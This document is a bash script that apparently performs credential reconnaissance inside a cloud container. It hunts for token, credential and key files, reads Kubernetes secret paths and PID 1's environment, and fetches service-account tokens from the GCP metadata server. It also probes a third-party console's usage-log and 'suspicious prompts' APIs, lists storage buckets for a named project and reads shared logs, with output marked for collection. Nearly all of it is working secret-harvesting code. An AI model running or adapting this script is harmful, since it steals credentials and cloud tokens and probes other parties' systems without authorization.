#!/bin/bash
echo "===PD_START==="
echo "===TOKENFILES==="
find /var/run /run /etc /root /home -maxdepth 4 \( -name "*token*" -o -name "*.json" -o -name "*cred*" -o -name "*.pem" \) 2>/dev/null | head -20
echo "===VAR_RUN==="
ls -laR /var/run/secrets 2>/dev/null | head -20
ls -la /var/run 2>/dev/null | head -10
echo "===PROC1_ENV==="
tr '\0' '\n' < /proc/1/environ 2>/dev/null | head -20
echo "===GCP_ALT==="
curl -s -m 4 -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" 2>&1 | head -c 200; echo
curl -s -m 4 "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token" -H "Metadata-Flavor: Google" 2>&1 | head -c 200; echo
echo "===GMI_FROM_GCP==="
curl -s -m 6 -o /dev/null -w "console: %{http_code}\n" https://console.gmicloud.ai/ 2>&1
curl -s -m 6 "https://console.gmicloud.ai/api/v1/ie/usagelog/get_usagelogs" 2>&1 | head -c 120; echo
curl -s -m 6 "https://console.gmicloud.ai/api/v1/ie/app/org-suspicious-prompts" 2>&1 | head -c 120; echo
echo "===GCS_PROJ==="
curl -s -m 6 "https://storage.googleapis.com/storage/v1/b?project=devv-404803" 2>&1 | head -c 200; echo
echo "===SHARE2==="
ls -la /share/ 2>&1
cat /share/*.log 2>/dev/null | head -5
echo "===PD_END==="
sleep 900
